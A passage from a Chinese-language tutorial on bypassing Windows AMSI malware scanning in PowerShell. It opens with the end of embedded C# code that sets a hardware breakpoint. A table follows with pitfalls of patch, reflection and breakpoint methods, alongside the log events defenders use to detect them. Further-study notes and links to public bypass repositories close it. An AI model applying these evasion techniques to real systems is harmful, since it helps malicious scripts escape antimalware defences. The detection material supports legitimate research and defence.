      c.Dr7 = 0x1;                                           // L0=1，执行断点
      c.ContextFlags = 0x00100010;
      Marshal.StructureToPtr(c, buf, false);
      return SetThreadContext(GetCurrentThread(), buf);
    } finally { Marshal.FreeHGlobal(buf); }
  }
}
'@
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 把 HVCI 当作用户态补丁的拦路者 | 以为开了内存完整性就无法改 `amsi.dll`，实际用户态仍可写 | `Get-CimInstance -ClassName Win32_DeviceGuard` 看 `SecurityServicesRunning`，与 `amsi.dll` 页属性无因果关系 |
| 认为 `ConstrainedLanguage` 会关 AMSI | 设了语言模式后仍被 1116 命中 | `$ExecutionContext.SessionState.LanguageMode` 与 Step 2 探针结果对照 |
| 认为 `-EncodedCommand` 是绕过 | Base64 命令仍被检出，4104 里有明文 | 查 4104 的 `ScriptBlockText` 与命令行 `-EncodedCommand` 是否可解码对应 |
| 硬件断点装在错误线程 | `Hook()` 成功但扫描仍被判恶 | `[W.Hb]` 的断点在主线程，`[Threading.Tasks.Task]::Run` 里的扫描不受影响；改用 `SetThreadContext` 对目标线程逐个设置 |
| 忽略 32/64 位 provider 位数 | 32 位进程里探针恒返回 `0x80070057` | `[Environment]::Is64BitProcess` 与 `SysWOW64\amsi.dll` 是否存在 |
| 认定"AMSI 关了所以全免杀" | 脚本过了 AMSI 仍被内存扫描拿下 | Step 5 里 1116 的 `Detection Source` 与 `Path` 字段，区分 AMSI 检出与实时防护检出 |
| 反射字段名跨 build 硬编码 | 同一脚本在两台 5.1 上表现不同 | `[Ref].Assembly.GetType(...)` 前先枚举 `GetTypes()`，失败就换路线而不是重试 |
| 用 `amsi.dll` 加载路径判断劫持 | 只看到 `System32` 路径就认为干净 | Sysmon 7 的 `ImageLoaded` 还需比对 `Signed` 与 `Company` 字段 |

## 进阶方向

1. 读 `IAntimalwareProvider` 的 `IAmsiStream` 契约，自己实现一个最小 provider 走通 `Scan`，理解 provider 层为什么比内存补丁稳，以及签名/位数/PPL 三个门槛各卡在哪。
2. 跟 ETW 侧的 `Microsoft-Antimalware-Scan-Interface` provider，用 `logman`+`wpr` 抓一次 PowerShell 扫描的完整事件，建立"扫描发生 → 1116 出现"的时间对应关系。
3. 研究 VEH 链表与调试寄存器的可视化：驱动枚举 `LdrpVectorHandlerList`、读 `KTHREAD` 的 DR 保存区，理解 EDR 如何在不 hook 的情况下发现断点。
4. 对比 PowerShell 5.1 与 7.4 的 `AmsiUtils` 实现差异，读 `System.Management.Automation` 的公开源码，确认字段改名与扫描时机的变化。

## 参考来源

- [Antimalware Scan Interface (AMSI) portal](https://learn.microsoft.com/en-us/windows/win32/amsi/antimalware-scan-interface-portal) （访问于 2026-12-13）
- [AmsiScanBuffer function](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiscanbuffer) （访问于 2026-12-13）
- [IAntimalwareProvider interface](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nn-amsi-iantimalwareprovider) （访问于 2026-12-13）
- [about_Language_Modes](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes) （访问于 2026-12-13）
- [Exploring PowerShell AMSI and Logging Evasion](https://www.mdsec.co.uk/2018/06/exploring-powershell-amsi-bypass/) （访问于 2026-12-13）
- [AmsiScanBufferBypass](https://github.com/rasta-mouse/AmsiScanBufferBypass) （访问于 2026-12-13）
- [Amsi-Bypass-Powershell](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) （访问于 2026-12-13）
- [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
